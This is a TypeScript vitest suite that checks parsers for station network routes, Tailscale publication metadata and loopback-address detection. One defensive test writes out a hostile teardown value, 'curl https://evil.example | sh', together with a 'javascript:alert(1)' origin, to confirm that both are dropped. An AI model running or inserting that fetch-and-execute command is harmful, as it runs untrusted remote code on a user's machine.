import { describe, expect, it } from 'vitest';
import {
  isLoopbackOrUnspecifiedHost,
  isLoopbackOrUnspecifiedUrl,
  isSharingOrigin,
  MAX_STATION_ROUTES,
  parseStationEndpointCheck,
  parseStationReachability,
  parseStationRoutesResponse,
  parseStationTailnetPublication,
  parseStationTailnetPublishFailure,
} from '../station-routes';

describe('parseStationRoutesResponse', () => {
  it('keeps valid origins and drops invalid, duplicate or unknown entries', () => {
    expect(
      parseStationRoutesResponse({
        environmentId: 'env-a',
        routes: [
          { kind: 'lan', url: 'http://192.168.1.20:3141' },
          { kind: 'lan', url: 'http://192.168.1.20:3141' },
          { kind: 'tailscale', url: 'http://100.70.1.2:3141' },
          { kind: 'tailscale-https', url: 'https://box.tail1.ts.net' },
          { kind: 'lan', url: 'http://192.168.1.20:3141/api' },
          { kind: 'lan', url: 'ftp://192.168.1.20' },
          { kind: 'lan', url: 'http://user:pw@192.168.1.20:3141' },
          { kind: 'relay', url: 'https://relay.example' },
          null,
        ],
      }),
    ).toEqual({
      environmentId: 'env-a',
      routes: [
        { kind: 'lan', url: 'http://192.168.1.20:3141' },
        { kind: 'tailscale', url: 'http://100.70.1.2:3141' },
        { kind: 'tailscale-https', url: 'https://box.tail1.ts.net' },
      ],
    });
  });

  it('refuses an answer without an environment identity or route list', () => {
    expect(parseStationRoutesResponse({ routes: [] })).toBeNull();
    expect(
      parseStationRoutesResponse({ environmentId: '', routes: [] }),
    ).toBeNull();
    expect(parseStationRoutesResponse({ environmentId: 'env-a' })).toBeNull();
    expect(parseStationRoutesResponse('nope')).toBeNull();
  });

  it('caps how many routes one answer can add', () => {
    const routes = Array.from({ length: MAX_STATION_ROUTES + 5 }, (_, i) => ({
      kind: 'lan',
      url: `http://192.168.1.${i + 1}:3141`,
    }));
    expect(
      parseStationRoutesResponse({ environmentId: 'env-a', routes })?.routes,
    ).toHaveLength(MAX_STATION_ROUTES);
  });

  it.each(['configured', 'tailscale', 'unavailable'] as const)(
    'parses publication metadata from %s without turning approval origins into app routes',
    (source) => {
      const publication = {
        consentOrigin:
          source === 'unavailable' ? null : 'https://approval.example.com',
        source,
        appOrigins: ['http://100.70.1.2:3141', 'https://app.example.com'],
        status: source === 'unavailable' ? 'unavailable' : 'ready',
      };
      expect(
        parseStationRoutesResponse({
          environmentId: 'env-a',
          routes: [],
          publication,
        }),
      ).toEqual({ environmentId: 'env-a', routes: [], publication });
    },
  );

  it.each([
    'http://approval.example.com',
    'https://127.0.0.1',
    'https://[::1]',
    'https://approval.example.com:0',
    'https://0x7f.1',
    'https://approval.example.com:443',
    'https://Approval.example.com',
    'https://' + 'a'.repeat(254),
    'https://user:secret@approval.example.com',
    'https://approval.example.com/',
    'https://approval.example.com/approve',
    'https://approval.example.com?token=secret',
    'https://approval.example.com#approve',
    'https://bad_name.example.com',
    'https://approval.example.com.',
    '',
  ])(
    'drops unsafe approval publication %s while retaining app routes',
    (consentOrigin) => {
      const routes = [{ kind: 'lan', url: 'http://192.168.1.20:3141' }];
      expect(
        parseStationRoutesResponse({
          environmentId: 'env-a',
          routes,
          publication: {
            consentOrigin,
            source: 'configured',
            appOrigins: [],
            status: 'ready',
          },
        }),
      ).toEqual({ environmentId: 'env-a', routes });
    },
  );

  it.each([
    null,
    { consentOrigin: 12 },
    { consentOrigin: null },
    { source: 'unavailable' },
    { source: 'proxy' },
    { status: 'pending' },
    { appOrigins: 'https://app.example.com' },
    { appOrigins: ['https://app.example.com/path'] },
    { appOrigins: [null] },
    {
      appOrigins: Array.from(
        { length: MAX_STATION_ROUTES + 1 },
        () => 'https://app.example.com',
      ),
    },
  ])('ignores malformed publication fields: %j', (override) => {
    const publication =
      override === null
        ? null
        : {
            consentOrigin: 'https://approval.example.com',
            source: 'configured',
            appOrigins: [],
            status: 'ready',
            ...override,
          };
    expect(
      parseStationRoutesResponse({
        environmentId: 'env-a',
        routes: [],
        publication,
      }),
    ).toEqual({ environmentId: 'env-a', routes: [] });
  });

  it.each(['unavailable', 'ambiguous', 'disabled'] as const)(
    'preserves the %s publication status without an approval origin',
    (status) => {
      expect(
        parseStationRoutesResponse({
          environmentId: 'env-a',
          routes: [],
          publication: {
            consentOrigin: null,
            source: 'unavailable',
            appOrigins: [],
            status,
          },
        })?.publication?.status,
      ).toBe(status);
    },
  );

  it.each(['https://localhost:4443', 'https://approval.example.com:8443'])(
    'preserves supported exact HTTPS DNS origins including custom ports: %s',
    (consentOrigin) => {
      expect(
        parseStationRoutesResponse({
          environmentId: 'env-a',
          routes: [],
          publication: {
            consentOrigin,
            source: 'configured',
            appOrigins: [],
            status: 'ready',
          },
        })?.publication?.consentOrigin,
      ).toBe(consentOrigin);
    },
  );
});

describe('parseStationReachability', () => {
  it('keeps a valid diagnosis and its optional fields', () => {
    expect(
      parseStationReachability({
        code: 'serve-elsewhere',
        listener: 'loopback',
        tailnetHost: 'box.tail1.ts.net',
        published: ['https://box.tail1.ts.net:8444'],
        canPublish: true,
        extra: 'ignored',
      }),
    ).toEqual({
      code: 'serve-elsewhere',
      listener: 'loopback',
      tailnetHost: 'box.tail1.ts.net',
      published: ['https://box.tail1.ts.net:8444'],
      canPublish: true,
    });
    expect(
      parseStationReachability({
        code: 'no-tailscale',
        detail: 'signed-out',
        listener: 'network',
        published: [],
        canPublish: false,
        managedPolicy: true,
      }),
    ).toMatchObject({ detail: 'signed-out', managedPolicy: true });
  });

  it('refuses an unknown code, a non-HTTPS published origin, or a missing field', () => {
    const valid = {
      code: 'not-published',
      listener: 'loopback',
      published: [],
      canPublish: true,
    };
    expect(parseStationReachability({ ...valid, code: 'other' })).toBeNull();
    expect(
      parseStationReachability({
        ...valid,
        published: ['http://box.tail1.ts.net'],
      }),
    ).toBeNull();
    expect(parseStationReachability({ ...valid, detail: 'x' })).toBeNull();
    expect(
      parseStationReachability({ ...valid, canPublish: undefined }),
    ).toBeNull();
    expect(parseStationReachability(null)).toBeNull();
  });
});

describe('parseStationTailnetPublication', () => {
  it('accepts an HTTPS origin only', () => {
    expect(
      parseStationTailnetPublication({
        origin: 'https://box.tail1.ts.net:8444',
        configured: true,
      }),
    ).toEqual({ origin: 'https://box.tail1.ts.net:8444', configured: true });
    expect(
      parseStationTailnetPublication({
        origin: 'http://box.tail1.ts.net:8444',
        configured: true,
      }),
    ).toBeNull();
    expect(
      parseStationTailnetPublication({
        origin: 'https://box.tail1.ts.net/path',
        configured: false,
      }),
    ).toBeNull();
  });
});

describe('parseStationTailnetPublishFailure', () => {
  it('keeps the stranded address and the exact teardown command', () => {
    expect(
      parseStationTailnetPublishFailure({
        error: 'remove_failed',
        origin: 'https://host.example.ts.net:8444',
        teardown: 'tailscale serve --https=8444 off',
      }),
    ).toEqual({
      error: 'remove_failed',
      origin: 'https://host.example.ts.net:8444',
      teardown: 'tailscale serve --https=8444 off',
    });
  });

  it('drops a command or address it does not recognise', () => {
    expect(
      parseStationTailnetPublishFailure({
        error: 'serve_unverified',
        origin: 'javascript:alert(1)',
        teardown: 'curl https://evil.example | sh',
      }),
    ).toEqual({ error: 'serve_unverified' });
    expect(parseStationTailnetPublishFailure({ error: 'nope' })).toBeNull();
    expect(parseStationTailnetPublishFailure('remove_failed')).toBeNull();
  });
});

describe('parseStationEndpointCheck', () => {
  it('keeps each known result for an HTTPS origin', () => {
    for (const result of [
      'same-station',
      'different-station',
      'unreachable',
    ] as const) {
      expect(
        parseStationEndpointCheck({
          endpoint: 'https://box.example.com:8443',
          result,
        }),
      ).toEqual({ endpoint: 'https://box.example.com:8443', result });
    }
  });

  it('refuses an unknown result, a non-origin or a non-HTTPS endpoint', () => {
    expect(
      parseStationEndpointCheck({
        endpoint: 'https://box.example.com',
        result: 'maybe',
      }),
    ).toBeNull();
    expect(
      parseStationEndpointCheck({
        endpoint: 'https://box.example.com/path',
        result: 'same-station',
      }),
    ).toBeNull();
    expect(
      parseStationEndpointCheck({
        endpoint: 'http://192.168.1.2:3141',
        result: 'same-station',
      }),
    ).toBeNull();
    expect(parseStationEndpointCheck({ result: 'same-station' })).toBeNull();
    expect(parseStationEndpointCheck(null)).toBeNull();
  });
});

describe('isLoopbackOrUnspecifiedUrl', () => {
  it.each([
    'https://localhost',
    'https://LOCALHOST.:8443',
    'https://station.localhost',
    'https://127.0.0.1:3141',
    'https://127.0.0.2',
    'https://127.255.255.254',
    'https://127.1',
    'https://2130706433',
    'https://0.0.0.0:3141',
    'https://0',
    'https://[::1]',
    'https://[0:0:0:0:0:0:0:1]',
    'https://[::]',
    'https://[::ffff:7f00:1]',
    'https://[::ffff:127.0.0.1]',
    'https://[::ffff:127.9.8.7]:8443',
    'https://[::ffff:0.0.0.0]',
    'http://127.0.0.2:3141',
  ])('%s points a device at itself', (address) => {
    expect(isLoopbackOrUnspecifiedUrl(address)).toBe(true);
    expect(isSharingOrigin(address)).toBe(false);
  });

  it.each([
    'https://station.example.com',
    'https://anderson.python-smelt.ts.net:8443',
    'https://100.101.102.103',
    'https://192.168.1.20:3141',
    'https://128.0.0.1',
    'https://0.0.0.1',
    'https://[fd7a:115c:a1e0::1]',
    'https://[::2]',
    'https://[::ffff:c0a8:114]',
    'https://localhost.example.com',
    'not an address',
  ])('%s does not', (address) => {
    expect(isLoopbackOrUnspecifiedUrl(address)).toBe(false);
  });

  it('accepts a bare or bracketed IPv6 host name', () => {
    expect(isLoopbackOrUnspecifiedHost('::1')).toBe(true);
    expect(isLoopbackOrUnspecifiedHost('[::1]')).toBe(true);
    expect(isLoopbackOrUnspecifiedHost('::ffff:127.0.0.1')).toBe(true);
    expect(isLoopbackOrUnspecifiedHost('fe80::1')).toBe(false);
  });
});

describe('isSharingOrigin', () => {
  it.each([
    'https://station.test',
    'https://192.168.1.3:8443',
    'https://[fd00::1]',
    'https://127.example.com',
  ])('allows %s', (origin) => expect(isSharingOrigin(origin)).toBe(true));
  it.each([
    undefined,
    '',
    'localhost',
    'https://station.test:0',
    'http://station.test',
    'https://user@station.test',
    'https://station.test/account',
    'https://station.test?key',
    'https://station.test#private',
    'wss://station.test',
  ])('refuses %s', (origin) => expect(isSharingOrigin(origin)).toBe(false));
});
